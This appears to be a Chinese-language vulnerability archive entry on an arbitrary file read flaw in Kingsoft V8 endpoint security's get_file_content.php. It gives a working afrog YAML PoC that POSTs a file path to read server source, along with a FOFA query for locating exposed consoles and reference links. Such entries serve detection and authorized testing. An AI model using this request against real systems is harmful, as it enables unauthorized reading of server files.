---
title: 'kingsoft-v8-get-file-content-file-read: 金山 V8 终端安全系统 get_file_content.php 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 金山V8终端安全系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/kingsoft-v8-get-file-content-file-read.yaml
biupoc_url: https://poc.biu.life/ti/vsQbrrDhTn0uql3Y5rEwQ_sMomZ8g3A-DDGWwE1jMcqE_vf5cLlbHFi1gmtVJX7VrS_tKB-AKAp4ebGdC3jVIQuMC-eehRyca8PycHDU_-c-v6oQoxS_Qh-bIB_bR65WCzdvD5HWXKw0iUdm3Z1l7OkuxzCHsvF-v9iO8Dv92_iy
references:
- https://peiqi.wgpsec.org/wiki/webapp/%E9%87%91%E5%B1%B1/%E9%87%91%E5%B1%B1%20V8%20%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%B3%BB%E7%BB%9F%20get_file_content.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://www.saury.net/1960.html
- https://www.hackjie.com/docs/3195.html
- https://github.com/tzwlhack/Vulnerability/blob/main/%E9%87%91%E5%B1%B1%20V8%20%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%B3%BB%E7%BB%9F%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://qkl.seebug.org/vuldb/ssvid-99354
- https://vulners.com/seebug/SSV:99228
- https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E9%87%91%E5%B1%B1%20V8%20%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%B3%BB%E7%BB%9F%20downfile.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/webapp/%E9%87%91%E5%B1%B1/%E9%87%91%E5%B1%B1%20V8%20%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%B3%BB%E7%BB%9F%20downfile.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://cn-sec.com/archives/759421.html
- https://cve.imfht.com/poc_detail/7ce1e92615fb1d2fdf50964a9f0e80c421eb3525?lang=en
---

# kingsoft-v8-get-file-content-file-read: 金山 V8 终端安全系统 get_file_content.php 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vsQbrrDhTn0uql3Y5rEwQ_sMomZ8g3A-DDGWwE1jMcqE_vf5cLlbHFi1gmtVJX7VrS_tKB-AKAp4ebGdC3jVIQuMC-eehRyca8PycHDU_-c-v6oQoxS_Qh-bIB_bR65WCzdvD5HWXKw0iUdm3Z1l7OkuxzCHsvF-v9iO8Dv92_iy) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：金山V8终端安全系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

金山 V8 终端安全系统 存在任意文件读取漏洞，攻击者可以通过漏洞下载服务器任意文件fofa: title="在线安装-V8+终端安全系统Web控制台"

## PoC

```yaml
id: kingsoft-v8-get-file-content-file-read

info:
  name: 金山 V8 终端安全系统 get_file_content.php 任意文件读取漏洞
  author: zan8in
  severity: high
  verified: false
  description: |-
    金山 V8 终端安全系统 存在任意文件读取漏洞，攻击者可以通过漏洞下载服务器任意文件
    fofa: title="在线安装-V8+终端安全系统Web控制台"
  tags: kingsoft,file-read
  created: 2023/10/13

rules:
  r0:
    request:
      method: POST
      path: /receive_file/get_file_content.php
      body: filepath=login.php
    expression: response.status == 200 && response.body.bcontains(b'<?php') && response.body.bcontains(b'"public/common.php"') && response.body.bcontains(b'HTTP_ACCEPT_LANGUAGE')
expression: r0()
```

独立文件：[`pocs/2025/2025_kingsoft-v8-get-file-content-file-read-金山-v8-终端安全系统-get-file-content-php-任意文件读取漏洞.yaml`](../../pocs/2025/2025_kingsoft-v8-get-file-content-file-read-金山-v8-终端安全系统-get-file-content-php-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/kingsoft-v8-get-file-content-file-read.yaml
- https://peiqi.wgpsec.org/wiki/webapp/%E9%87%91%E5%B1%B1/%E9%87%91%E5%B1%B1%20V8%20%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%B3%BB%E7%BB%9F%20get_file_content.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://www.saury.net/1960.html
- https://www.hackjie.com/docs/3195.html
- https://github.com/tzwlhack/Vulnerability/blob/main/%E9%87%91%E5%B1%B1%20V8%20%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%B3%BB%E7%BB%9F%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://qkl.seebug.org/vuldb/ssvid-99354
- https://vulners.com/seebug/SSV:99228
- https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E9%87%91%E5%B1%B1%20V8%20%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%B3%BB%E7%BB%9F%20downfile.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/webapp/%E9%87%91%E5%B1%B1/%E9%87%91%E5%B1%B1%20V8%20%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%B3%BB%E7%BB%9F%20downfile.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://cn-sec.com/archives/759421.html
- https://cve.imfht.com/poc_detail/7ce1e92615fb1d2fdf50964a9f0e80c421eb3525?lang=en
